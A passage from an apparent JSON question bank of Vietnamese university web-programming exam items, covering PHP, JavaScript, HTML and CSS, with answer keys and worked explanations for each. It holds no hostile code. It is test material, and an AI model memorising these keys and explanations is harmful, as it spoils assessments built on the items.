   "q": "Kết quả là gì?\n```php\ndefine('PI', 3.14159625);\ndefine('_PI', \"3.14159625\");\n$radius = 10;\nif (PI == _PI) {\n    $area = (int)PI * $radius * 2;\n    echo $area;\n} else {\n    echo \"BK.HCM\";\n}\n```",
   "options": [
    "60",
    "62.831925",
    "62",
    "BK.HCM"
   ],
   "key": [
    0
   ],
   "source": "Đề HK212, câu 5",
   "why": "1. `==` ép chuỗi `\"3.14159625\"` thành số nên bằng nhau.\n2. `(int)` có độ ưu tiên cao hơn phép nhân: `(int)PI` = 3 **trước**, rồi 3 × 10 × 2 = **60**.\nNếu viết `(int)(PI * $radius * 2)` thì mới ra 62.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk212"
  },
  {
   "section": "HK212 · Câu 5",
   "q": "Kết quả là gì?\n```php\n$x = 1;\nif ($x == 2)\n    echo \"BK\";\nelse if ($x = 2)\n    echo $x;\nelse\n    echo \"HCM\";\n```",
   "options": [
    "BK",
    "1",
    "2",
    "HCM"
   ],
   "key": [
    2
   ],
   "source": "Đề HK212, câu 5",
   "why": "1. `$x == 2`: so sánh 1 với 2, sai.\n2. `$x = 2`: đây là phép **gán**, giá trị là 2 nên coi là đúng. In `$x` = **2**.\n**Tránh nhầm:** `=` gán, `==` so sánh giá trị, `===` so sánh cả kiểu.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk212"
  },
  {
   "section": "HK212-CN · Câu 2",
   "q": "Console in ra gì?\n```js\nvar a = '9';\nvar b = 12 + 6 + a;\nconsole.log(b);\nconsole.log(parseInt(b) + a);\n```",
   "options": [
    "`27` và `36`",
    "`189` và `1899`",
    "`1269` và `12699`",
    "`189` và `198`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK212-CN, câu 2",
   "why": "1. Cộng từ trái: 12 + 6 = 18 (số), rồi 18 + '9' = `'189'` (nối chuỗi).\n2. `parseInt('189')` = 189 (số), nhưng cộng với `'9'` là chuỗi nên lại nối: `'1899'`.\n**Tránh nhầm:** `'9' + 12 + 6` thì ra `'9126'`, vì gặp chuỗi ngay từ đầu.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk212cn"
  },
  {
   "section": "HK212-CN · Câu 2",
   "q": "Console in ra gì?\n```js\nvar arr = [5,4,3,2,1];\narr = arr.reverse();\narr = arr.slice(1).shift();\nconsole.log(arr);\n```",
   "options": [
    "1",
    "2",
    "4",
    "`[2,3,4,5]`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK212-CN, câu 2",
   "why": "1. `reverse()` → `[1,2,3,4,5]`\n2. `slice(1)` lấy từ chỉ số 1 → `[2,3,4,5]`\n3. `shift()` lấy ra và **trả về phần tử đầu** → **2**\n**Tránh nhầm:** `shift` lấy đầu, `pop` lấy cuối, `unshift` thêm đầu, `push` thêm cuối.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk212cn"
  },
  {
   "section": "HK212-CN · Câu 2",
   "q": "Kết quả của `str.match(patt1)` là gì?\n```js\nvar str = \"Khoa KH&KT May Tinh\";\nvar patt1 = /[^ht\\siT]/g;\n```",
   "options": [
    "`['h','T','T','i','h']`",
    "`['Khoa','KH&KT','May','Tinh']`",
    "`['K','o','a','K','H','&','K','M','a','y','n']`",
    "`'KoaKH&KMayn'`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK212-CN, câu 2",
   "why": "`[^...]` là phủ định: lấy mọi ký tự **trừ** `h`, `t`, khoảng trắng, `i`, `T`. Có cờ `g` nên `match` trả về **mảng** các ký tự khớp, không phải một chuỗi.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk212cn"
  },
  {
   "section": "HK212-CN · Câu 2",
   "q": "Console in ra gì?\n```js\nvar grade = \"A\";\nvar result = \"\";\nswitch (grade) {\n  case 'A': result += \" 8\";\n  case 'B': result += \" 6\";\n  default:  result += \" 0\";\n}\nconsole.log(result);\n```",
   "options": [
    "` 8`",
    "` 14`",
    "` 8 6 0`",
    "` 8 0`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK212-CN, câu 2",
   "why": "Không có `break` nên khớp `'A'` xong thì chạy **lọt** hết các case bên dưới. `result` là chuỗi nên `+=` nối chuỗi: `\" 8\" + \" 6\" + \" 0\"`.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk212cn"
  },
  {
   "section": "HK212-CN · Câu 4",
   "q": "Kết quả là gì?\n```php\n$arr = [\"1\", \"2\", 1.5 => \"4\", \"3\"];\n$arr[] = \"7\";\necho $arr[2];\n```",
   "options": [
    "2",
    "4",
    "3",
    "7"
   ],
   "key": [
    2
   ],
   "source": "Đề HK212-CN, câu 4",
   "why": "1. `\"1\"` ở khóa 0, `\"2\"` ở khóa 1.\n2. Khóa `1.5` bị cắt thành **1**, nên `\"4\"` đè lên `\"2\"`.\n3. `\"3\"` nhận khóa kế tiếp là 2. `\"7\"` ở khóa 3.\n`$arr[2]` = **3**. (PHP 8.1 trở lên có thêm cảnh báo deprecated vì khóa số thực.)",
   "lo": "L.O.2.1",
   "exam": 4,
   "ex": "hk212cn"
  },
  {
   "section": "HK212-CN · Câu 4",
   "q": "Kết quả là gì?\n```php\n$x = 5;\necho $x . ($x+++$x++ . $x---$x--);\n```",
   "options": [
    "5121",
    "5111",
    "111",
    "5101"
   ],
   "key": [
    1
   ],
   "source": "Đề HK212-CN, câu 4",
   "why": "1. Bên ngoài: `5` nối với phần trong ngoặc.\n2. `$x++ + $x++` = 5 + 6 = 11 (x = 7).\n3. `$x-- - $x--` = 7 − 6 = 1.\n4. Trong ngoặc: `11 . 1` = `111`.\nKết quả **5111**.",
   "lo": "L.O.2.1",
   "exam": 4,
   "ex": "hk212cn"
  },
  {
   "section": "HK212-CN · Câu 4",
   "q": "Kết quả là gì?\n```php\nclass A {\n    public $name = '0';\n    private $surname = '0';\n    public function __isset($property) { return true; }\n}\n$a = new A;\n$empty = empty($a->name);\n$set = isset($a->surname);\nif ($empty === $set) { echo \"Yes\"; } else { echo \"No\"; }\n```",
   "options": [
    "Yes",
    "No",
    "1",
    "Lỗi vì `surname` là private"
   ],
   "key": [
    0
   ],
   "source": "Đề HK212-CN, câu 4",
   "why": "1. `empty('0')` là `true`, vì `'0'` được coi là rỗng.\n2. `isset` với thuộc tính private từ bên ngoài sẽ gọi `__isset()`, trả về `true`.\n3. `true === true` → **Yes**.",
   "lo": "L.O.2.1",
   "exam": 4,
   "ex": "hk212cn"
  },
  {
   "section": "HK212-CN · Câu 4",
   "q": "Kết quả của `var_dump($truth == $pr)` là gì?\n```php\n$a = true;\n$b = false;\n$truth = $a && $b;\n$pr = $a and $b;\nvar_dump($truth == $pr);\n```",
   "options": [
    "`bool(true)`",
    "`bool(false)`",
    "`int(1)`",
    "`NULL`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK212-CN, câu 4",
   "why": "Độ ưu tiên: `&&` > `=` > `and`.\n1. `$truth = ($a && $b)` = `false`.\n2. `($pr = $a) and $b`, nên `$pr` = `true`.\n3. `false == true` → `bool(false)`.\n**Mẹo:** trong PHP luôn dùng `&&`, `||` thay cho `and`, `or`.",
   "lo": "L.O.2.1",
   "exam": 4,
   "ex": "hk212cn"
  },
  {
   "section": "HK192 · Câu 1",
   "q": "Tài liệu HTML5 sau có 4 lỗi. Phương án nào **không** phải là lỗi?\n```html\n<head>\n  <title>Khoa KH&amp;KT Máy Tính</title>\n  <link src=\"style.css\" type=\"text/css\" rel=\"stylesheet\" />\n</head>\n<body>\n  <h1>Bộ môn Hệ Thống và Mạng Máy Tính:</h2>\n  <a>Trang chủ: <href>https://cse.hcmut.edu.vn</href></a>\n  <ol>\n    <li>Mạng máy tính<li>\n    <li>Lập trình web</li>\n  </ol>\n</body>\n```",
   "options": [
    "`<link>` dùng `src`",
    "`<h1>` đóng bằng `</h2>`",
    "Khai báo `<a>` với thẻ `<href>`",
    "`<link>` có dấu `/` ở cuối"
   ],
   "key": [
    3
   ],
   "source": "Đề HK192, câu 1",
   "why": "4 lỗi: `<link>` phải dùng `href`; `<h1>` đóng sai; `href` là **thuộc tính** của `<a>`, không phải thẻ; `<li>` đầu tiên thiếu dấu `/` ở thẻ đóng.\n`<link ... />` hợp lệ: HTML5 cho phép có hoặc không có dấu `/` ở phần tử rỗng.",
   "lo": "L.O.4.2",
   "exam": 1,
   "ex": "hk192"
  },
  {
   "section": "HK192 · Câu 2",
   "q": "Cho cây sau. Bộ chọn `ol.class-1 > li` chọn những id nào?\n```html\n<div id=\"title-1\">\n  <div id=\"div-1\" class=\"class-1\"><p id=\"paragraph-1\">Lập trình web</p></div>\n  <h2 id=\"title-2\"><em id=\"em-1\">Thông tin môn học</em></h2>\n</div>\n<p id=\"subtitle-1\">Chủ đề:</p>\n<ol id=\"list-1\" class=\"class-1\">\n  <li id=\"topic-1\">Giới thiệu HTML</li>\n  <li id=\"topic-3\" class=\"class-1\">Giới thiệu Javascript\n    <ol id=\"list-2\"><li id=\"sub-1\">DOM</li><li id=\"sub-2\">Ajax</li></ol>\n  </li>\n</ol>\n```",
   "options": [
    "topic-1, topic-3, sub-1, sub-2",
    "topic-1, topic-3",
    "topic-3",
    "sub-1, sub-2"
   ],
   "key": [
    1
   ],
   "source": "Đề HK192, câu 2",
   "why": "`ol.class-1` chỉ có `list-1`. `> li` lấy **con trực tiếp**: topic-1, topic-3. Hai mục sub nằm trong `list-2`, mà `list-2` không có class-1.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk192"
  },
  {
   "section": "HK192 · Câu 2",
   "q": "Với cùng cây ở trên, bộ chọn `div + p, #topic-1 ~ li` chọn những id nào?",
   "options": [
    "paragraph-1, topic-3",
    "subtitle-1, topic-1, topic-3",
    "subtitle-1, topic-3",
    "subtitle-1"
   ],
   "key": [
    2
   ],
   "source": "Đề HK192, câu 2",
   "why": "1. `div + p`: thẻ p là **em kế ngay sau** một div. `subtitle-1` đứng ngay sau `title-1`. (`paragraph-1` nằm **trong** div nên không tính.)\n2. `#topic-1 ~ li`: mọi li là em **phía sau** topic-1: `topic-3`.\n**Mẹo:** `+` là em liền kề, `~` là mọi em phía sau, `>` là con, dấu cách là con cháu.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk192"
  },
  {
   "section": "HK192 · Câu 2",
   "q": "Với cùng cây ở trên, bộ chọn `ul li, .h2 em` chọn những phần tử nào?",
   "options": [
    "em-1",
    "topic-1, topic-3",
    "Không phần tử nào",
    "em-1, topic-1, topic-3"
   ],
   "key": [
    2
   ],
   "source": "Đề HK192, câu 2",
   "why": "Trang không có thẻ `<ul>` (chỉ có `<ol>`). `.h2` tìm **class** tên h2, mà trang chỉ có **thẻ** `<h2>`. Vì vậy không chọn được gì.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk192"
  },
  {
   "section": "HK192 · Câu 3",
   "q": "Mã chạy trong trình duyệt. Console in ra gì?\n```js\nvar x = \"10\";\nfunction f() {\n  var x = \"4\";\n  console.log(this.x);\n  function g() { console.log(x); }\n  g();\n}\nf();\n```",
   "options": [
    "4 và 10",
    "10 và 4",
    "4 và 4",
    "undefined và 4"
   ],
   "key": [
    1
   ],
   "source": "Đề HK192, câu 3",
   "why": "1. Gọi `f()` bình thường thì `this` là `window`. `var x` toàn cục trở thành `window.x` = **10**.\n2. `g` tìm `x` theo nơi **khai báo** hàm: thấy `x` của `f` = **4**.\nNếu dùng `let x = \"10\"` thì `window.x` không có, in `undefined`.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk192"
  },
  {
   "section": "HK192 · Câu 3",
   "q": "Console in ra gì?\n```js\nvar arr = [1, 2, 3, 4];\nconsole.log(arr.length);\narr[20] = 2;\nconsole.log(arr.length);\n```",
   "options": [
    "4 và 21",
    "4 và 5",
    "4 và 20",
    "4 và Lỗi"
   ],
   "key": [
    0
   ],
   "source": "Đề HK192, câu 3",
   "why": "Độ dài = chỉ số lớn nhất + 1. Ban đầu 3 + 1 = 4, sau khi gán ở vị trí 20 thì là 20 + 1 = 21.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk192"
  },
  {
   "section": "HK192 · Câu 3",
   "q": "Console in ra gì?\n```js\nfunction fn() { return 20; }\nif (true) {\n  function fn() { return 10; }\n}\nconsole.log(fn());\n```",
   "options": [
    "20",
    "10",
    "undefined",
    "Lỗi khai báo trùng"
   ],
   "key": [
    1
   ],
   "source": "Đề HK192, câu 3",
   "why": "Khi chạy tới khối `if`, hàm `fn` bên trong được gán đè lên `fn` bên ngoài (chế độ thường, không phải strict mode), nên in **10**.\nỞ strict mode, hàm trong khối chỉ sống trong khối, khi đó in 20.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk192"
  },
  {
   "section": "HK192 · Câu 3",
   "q": "Console in ra gì?\n```js\nvar grade = 'A'; var result = 0;\nswitch (grade) {\n  case 'A': result += 10;\n  case 'B': result += 9;\n  case 'C': result += 8;\n  default:  result += 0;\n}\nconsole.log(result);\n```",
   "options": [
    "10",
    "19",
    "27",
    "0"
   ],
   "key": [
    2
   ],
   "source": "Đề HK192, câu 3",
   "why": "Thiếu `break` nên chạy lọt từ `'A'` xuống hết: 10 + 9 + 8 + 0 = **27**.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk192"
  },
  {
   "section": "HK192 · Câu 5",
   "q": "Bảng đáp án kèm đề (thời PHP 7) ghi kết quả nào?\n```php\nfunction calc($price, $tax = \"\") {\n    $total = $price + ($price * $tax);\n    echo \"$total\";\n}\ncalc(42);\n```",
   "options": [
    "0",
    "42",
    "84",
    "Không in gì"
   ],
   "key": [
    1
   ],
   "source": "Đề HK192, câu 5",
   "why": "Thời PHP 7, chuỗi rỗng trong phép nhân được coi là **0** (kèm warning): 42 + 42 × 0 = **42**.\n**Lưu ý:** từ PHP 8, nhân số với chuỗi không phải số gây `TypeError`. Khi thi, nếu các phương án không có \"Lỗi\" thì chọn 42.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk192"
  },
  {
   "section": "HK192 · Câu 5",
   "q": "Kết quả là gì?\n```php\nsession_start();\n$count = 0;\n$_SESSION[\"key1\"] = 2;\n$_SESSION[\"key2\"] = 4;\nsession_destroy();\n$count = count($_SESSION);\necho $count;\n```",
   "options": [
    "0",
    "2",
    "6",
    "Lỗi"
   ],
   "key": [
    1
   ],
   "source": "Đề HK192, câu 5",
   "why": "`session_destroy()` xóa dữ liệu phiên trên server nhưng mảng `$_SESSION` của lần chạy hiện tại vẫn còn 2 phần tử. `count` đếm **số phần tử**, không cộng giá trị.",
   "lo": "L.O.2.2",
   "exam": 5,
   "ex": "hk192"
  },
  {
   "section": "HK191 · Câu 1",
   "q": "Theo W3C Validator, phương án nào **không** phải là lỗi trong tài liệu sau?\n```html\n<!DOCTYPE html>\n<html>\n<title>Trường Đại Học Bách Khoa</title>\n<head>\n  <meta charset=\"UTF-8\">\n  <style type=\"text/css\">\n    a:link { color: blue }\n    .wrapper { bgcolor: yellow; }\n  </style>\n</head>\n<body>\n  <div class=\"wrapper\">\n    <h1>Khoa KH&KT Máy Tính</h1>\n    <p><a href=\"https://cse.hcmut.edu.vn\" target=\"blank\">Trang chủ</a>\n  </div>\n  </p>\n</body>\n</html>\n```",
   "options": [
    "`<title>` nằm ngoài `<head>`",
    "`bgcolor` không phải thuộc tính CSS",
    "`</p>` đóng sau `</div>`",
    "Thẻ `<meta charset>` không có thẻ đóng"
   ],
   "key": [
    3
   ],
   "source": "Đề HK191, câu 1 (đề không kèm đáp án, trang tự giải)",
   "why": "`<meta>` là phần tử rỗng nên không có thẻ đóng. Các lỗi cần sửa:\n1. Đưa `<title>` vào `<head>`.\n2. `bgcolor` → `background-color`.\n3. Đóng `</p>` trước `</div>`.\n4. `target=\"blank\"` → `_blank`.\n5. `&` nên viết `&amp;`.",
   "lo": "L.O.4.2",
   "exam": 1,
   "ex": "hk191"
  },
  {
   "section": "HK191 · Câu 2",
   "q": "Dòng chữ \"Môn học Lập trình web\" có màu gì?\n```html\n<style>\n  text span { color: red !important }\n  span { color: blue }\n  h1 { color: green !important }\n  h1 span { color: black }\n  p span { color: yellow !important }\n  span.text { color: green !important }\n  h1 > span { color: orange }\n</style>\n<h1><div><p>\n  <span class=\"text\">Môn học Lập trình web</span>\n</p></div></h1>\n```",
   "options": [
    "Vàng",
    "Xanh lá cây",
    "Đỏ",
    "Đen"
   ],
   "key": [
    1
   ],
   "source": "Đề HK191, câu 2 (đề không kèm đáp án, trang tự giải)",
   "why": "1. `text span`: `text` không có dấu chấm nên tìm **thẻ** `<text>`, không khớp.\n2. `h1 { green !important }` chỉ áp lên h1, span chỉ kế thừa.\n3. Còn hai quy tắc `!important` khớp trực tiếp: `p span` (0,0,2) và `span.text` (0,1,1).\n4. Cùng `!important` thì so độ ưu tiên: `span.text` thắng → **xanh lá**.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk191"
  },
  {
   "section": "HK191 · Câu 5",
   "q": "Theo PHP 7 (thời điểm ra đề), kết quả là gì (bỏ qua warning)?\n```php\n$a = \"PHP\";\n$a = $a + 1;\necho $a;\n```",
   "options": [
    "PHP1",
    "1",
    "0",
    "PHP"
   ],
   "key": [
    1
   ],
   "source": "Đề HK191, câu 5 (đề không kèm đáp án, trang tự giải)",
   "why": "`+` trong PHP luôn là **cộng số**, không nối chuỗi. \"PHP\" không phải số nên coi là 0: 0 + 1 = **1**, kèm warning. Muốn nối chuỗi phải dùng dấu chấm.\n**Lưu ý:** từ PHP 8, câu này gây `TypeError: Unsupported operand types: string + int`.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk191"
  },
  {
   "section": "HK191 · Câu 5",
   "q": "Kết quả là gì?\n```php\nfunction changeValue($y) {\n    $y = $y + 1;\n}\n$myNumber = 8;\nchangeValue($myNumber);\necho $myNumber;\n```",
   "options": [
    "9",
    "8",
    "Không in gì",
    "Lỗi"
   ],
   "key": [
    1
   ],
   "source": "Đề HK191, câu 5 (đề không kèm đáp án, trang tự giải)",
   "why": "Mặc định PHP truyền tham số **theo giá trị**: hàm chỉ sửa bản sao. Muốn đổi biến gốc phải thêm `&`: `function changeValue(&$y)`, khi đó in 9.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk191"
  },
  {
   "section": "HK191 · Câu 5",
   "q": "Kết quả của hai lệnh `echo` lần lượt là gì?\n```php\n$x = 5;\n$x = $x+++$x++;\necho $x;\necho \"\\n\";\n$x = $x---$x--;\necho $x;\n```",
   "options": [
    "10 và 0",
    "11 và 1",
    "12 và 1",
    "11 và 0"
   ],
   "key": [
    1
   ],
   "source": "Đề HK191, câu 5 (đề không kèm đáp án, trang tự giải)",
   "why": "1. `$x++ + $x++` = 5 + 6 = 11, gán vào x → **11**.\n2. `$x-- - $x--` = 11 − 10 = 1, gán vào x → **1**.\nPhép gán chạy sau cùng nên đè lên mọi thay đổi do `++`, `--` gây ra.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk191"
  },
  {
   "section": "HK191 · Câu 5",
   "q": "Kết quả là gì?\n```php\nsession_start();\n$count = 0;\n$_SESSION[\"key1\"] = 2;\n$_SESSION[\"key2\"] = 4;\nsession_destroy();\n$count = count($_SESSION);\necho $count;\n```",
   "options": [
    "0",
    "6",
    "2",
    "1"
   ],
   "key": [
    2
   ],
   "source": "Đề HK191, câu 5 (đề không kèm đáp án, trang tự giải)",
   "why": "`session_destroy()` không xóa mảng `$_SESSION` trong lần chạy hiện tại, nên vẫn còn 2 phần tử. Bản in của đề thiếu dấu `=` ở dòng key1, đây là lỗi in.",
   "lo": "L.O.2.2",
   "exam": 5,
   "ex": "hk191"
  },
  {
   "section": "KT chương · Câu 1",
   "q": "HTML là viết tắt của cụm từ nào sau đây?",
   "options": [
    "Tất cả đều sai",
    "Hyper Text Markup Language",
    "High Text Markup Language",
    "Hyper Tabular Markup Language"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 1",
   "why": "HTML là ngôn ngữ **đánh dấu** siêu văn bản, không phải ngôn ngữ lập trình: nó mô tả cấu trúc, không có điều kiện hay vòng lặp.",
   "lo": "L.O.1.2",
   "exam": 1,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 2",
   "q": "Đâu là thẻ bắt đầu để khai báo một đoạn văn bản (paragraph)?",
   "options": [
    "`<br>`",
    "`<p>`",
    "`<td>`",
    "`<tr>`"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 2",
   "why": "`<p>` tạo đoạn văn. `<br>` chỉ xuống dòng, `<tr>` là hàng của bảng, `<td>` là ô dữ liệu.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 3",
   "q": "Cỡ chữ mặc định của loại phần tử nào sau đây là nhỏ nhất?",
   "options": [
    "`h1`",
    "`h2`",
    "`h3`",
    "`h4`"
   ],
   "key": [
    3
   ],
   "source": "Đề KT chương, câu 3",
   "why": "Số càng lớn, chữ càng nhỏ: h1 lớn nhất, h6 nhỏ nhất. Trong 4 phương án thì h4 nhỏ nhất.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 4",
   "q": "Các thẻ nào được dùng để mô tả một danh sách không thứ tự (danh sách với bullets)",
   "options": [
    "Tất cả đều sai",
    "`ol` và `li`",
    "`ul` và `li`",
    "`ul` và `ol`"
   ],
   "key": [
    2
   ],
   "source": "Đề KT chương, câu 4",
   "why": "**ul** = unordered (dấu chấm), **ol** = ordered (đánh số). Mỗi mục đều là `<li>`.",
   "lo": "L.O.1.2",
   "exam": 4,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 5",
   "q": "Thẻ nào dưới đây được khai báo đầu tiên trong một tài liệu HTML",
   "options": [
    "`<body>`",
    "`<title>`",
    "`<head>`",
    "`<html>`"
   ],
   "key": [
    3
   ],
   "source": "Đề KT chương, câu 5",
   "why": "Thứ tự: `<!DOCTYPE html>` (khai báo, không phải thẻ) → `<html>` → `<head>` → `<title>` → `<body>`.",
   "lo": "L.O.1.2",
   "exam": 5,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 6",
   "q": "Đâu là cú pháp HTML đúng để chèn một hình ảnh vào trang web?",
   "options": [
    "`<img href=\"image.gif\" />`",
    "`<img src=\"image.gif\" />`",
    "`<img>image.gif`",
    "`<image src=\"image.gif\" />`"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 6",
   "why": "Thẻ `img`, thuộc tính `src`. **Mẹo:** ảnh, script, iframe dùng `src`; liên kết `<a>` và `<link>` dùng `href`.",
   "lo": "L.O.1.2",
   "exam": 6,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 7",
   "q": "Thẻ `<a>` được dùng để?",
   "options": [
    "Chèn hình ảnh vào tài liệu HTML",
    "Tất cả đều đúng",
    "Chèn liên kết vào tài liệu HTML",
    "Chèn tiêu đề vào tài liệu HTML"
   ],
   "key": [
    2
   ],
   "source": "Đề KT chương, câu 7",
   "why": "`<a>` là anchor (mỏ neo). Có thể trỏ tới trang khác (`href=\"b.html\"`) hoặc tới một vị trí trong trang (`href=\"#phan2\"`).",
   "lo": "L.O.1.2",
   "exam": 7,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 8",
   "q": "CSS selector nào đúng để chọn tất cả các phần tử input có giá trị của thuộc tính name kết thúc bằng từ khoá blue",
   "options": [
    "`input[name^=blue]`",
    "`input[name*=blue]`",
    "Tất cả đều sai",
    "`input[name$=blue]`"
   ],
   "key": [
    3
   ],
   "source": "Đề KT chương, câu 8",
   "why": "`$=` kết thúc bằng, `^=` bắt đầu bằng, `*=` có chứa.",
   "lo": "L.O.1.2",
   "exam": 8,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 9",
   "q": "Muốn tạo hiệu ứng chữ đậm cho phần tử, thuộc tính CSS nào sẽ được sử dụng",
   "options": [
    "`font-family`",
    "`font-weight`",
    "`font-style`",
    "`text-decoration`"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 9",
   "why": "\"Weight\" là độ nặng, tức nét chữ dày. `font-weight: bold` tương đương `700`.",
   "lo": "L.O.1.2",
   "exam": 9,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 10",
   "q": "Thuộc tính CSS nào dùng để điều khiển kích cỡ chữ của một phần tử",
   "options": [
    "`font-size`",
    "`font-style`",
    "`text-style`",
    "`text-size`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 10",
   "why": "CSS không có `text-size` hay `text-style`.",
   "lo": "L.O.1.2",
   "exam": 10,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 11",
   "q": "Mã CSS nào dùng để tạo ra chữ màu đỏ cho tất cả các đoạn văn bản trong tài liệu HTML",
   "options": [
    "`all.p {color: #998877;}`",
    "`p.all {color: red;}`",
    "`p {color: red;}`",
    "`p.all {color: #990000;}`"
   ],
   "key": [
    2
   ],
   "source": "Đề KT chương, câu 11",
   "why": "Chọn theo tên thẻ thì viết thẳng `p`. `p.all` chỉ chọn thẻ p **có class \"all\"**.",
   "lo": "L.O.1.2",
   "exam": 11,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 12",
   "q": "CSS là từ viết tắt của",
   "options": [
    "Computer Style Sheets",
    "Cascading Style Sheets",
    "Colorful Style Sheets",
    "Creative Style Sheets"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 12",
   "why": "**Cascading** nghĩa là \"xếp tầng\": nhiều quy tắc cùng áp lên một phần tử, quy tắc nào thắng do độ ưu tiên và thứ tự quyết định.",
   "lo": "L.O.1.2",
   "exam": 12,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 13",
   "q": "Cú pháp đúng để chèn file mystyle.css vào tài liệu HTML (external CSS) là",
   "options": [
    "Tất cả đều sai",
    "`<link rel=\"stylesheet\" type=\"text/css\" href=\"mystyle.css\">`",
    "`<style src=\"mystyle.css\">`",
    "`<stylesheet>mystyle.css</stylesheet>`"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 13",
   "why": "Dùng `<link>` trong `<head>`, bắt buộc có `rel=\"stylesheet\"` và `href`. Thẻ `<style>` không có thuộc tính `src`.",
   "lo": "L.O.1.2",
   "exam": 13,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 14",
   "q": "Thẻ nào được sử dụng để chèn mã internal CSS vào trong tài liệu HTML",
   "options": [
    "`<style>`",
    "`<script>`",
    "`<link>`",
    "`<css>`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 14",
   "why": "`<style>` đặt trong `<head>`. `<link>` dành cho external.",
   "lo": "L.O.1.2",
   "exam": 14,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 15",
   "q": "Cú pháp khai báo CSS nào sau đây là đúng",
   "options": [
    "`{body:color=black;}`",
    "`body:color=black;`",
    "`body {color: black;}`",
    "`{body;color:black;}`"
   ],
   "key": [
    2
   ],
   "source": "Đề KT chương, câu 15",
   "why": "Mẫu: `bộ-chọn { thuộc-tính: giá-trị; }`. Dùng dấu hai chấm, không dùng dấu bằng.",
   "lo": "L.O.1.2",
   "exam": 15,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 16",
   "q": "Thuộc tính CSS nào được dùng để thay đổi màu nền của phần tử",
   "options": [
    "`color`",
    "`bgcolor`",
    "`backgroundColor`",
    "`background-color`"
   ],
   "key": [
    3
   ],
   "source": "Đề KT chương, câu 16",
   "why": "`color` là màu **chữ**. `bgcolor` là thuộc tính HTML cũ. `backgroundColor` là cách viết trong **JavaScript**: `el.style.backgroundColor`.",
   "lo": "L.O.1.2",
   "exam": 16,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 17",
   "q": "CSS selector nào đúng để chọn phần tử có id là demo",
   "options": [
    "`.demo`",
    "`demo`",
    "`#demo`",
    "`*demo`"
   ],
   "key": [
    2
   ],
   "source": "Đề KT chương, câu 17",
   "why": "`#` cho id, `.` cho class, không ký hiệu là tên thẻ.",
   "lo": "L.O.1.2",
   "exam": 17,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 18",
   "q": "Khai báo nào đúng cho độ rộng đường viền: trên 10px, dưới 5px, trái 20px, phải 1px",
   "options": [
    "`border-width:10px 20px 5px 1px`",
    "`border-width:5px 20px 10px 1px`",
    "`border-width:10px 5px 20px 1px`",
    "`border-width:10px 1px 5px 20px`"
   ],
   "key": [
    3
   ],
   "source": "Đề KT chương, câu 18",
   "why": "Thứ tự theo **chiều kim đồng hồ**: trên → phải → dưới → trái (TRBL). Vậy: 10 (trên), 1 (phải), 5 (dưới), 20 (trái).",
   "lo": "L.O.1.2",
   "exam": 18,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 19",
   "q": "Để điều chỉnh margin bên trái của phần tử block, ta dùng thuộc tính nào",
   "options": [
    "`text-indent`",
    "`margin`",
    "`indent`",
    "`margin-left`"
   ],
   "key": [
    3
   ],
   "source": "Đề KT chương, câu 19",
   "why": "`text-indent` thụt đầu dòng của đoạn văn, không phải lề của phần tử.",
   "lo": "L.O.1.2",
   "exam": 19,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 20",
   "q": "Khoảng cách giữa biên của phần tử và nội dung bên trong phần tử đó do thuộc tính nào quy định",
   "options": [
    "`padding`",
    "`font-weight`",
    "`text-indent`",
    "`margin`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 20",
   "why": "Từ trong ra ngoài: content → **padding** → border → **margin**. Padding ở trong viền, margin ở ngoài viền.",
   "lo": "L.O.1.2",
   "exam": 20,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 21",
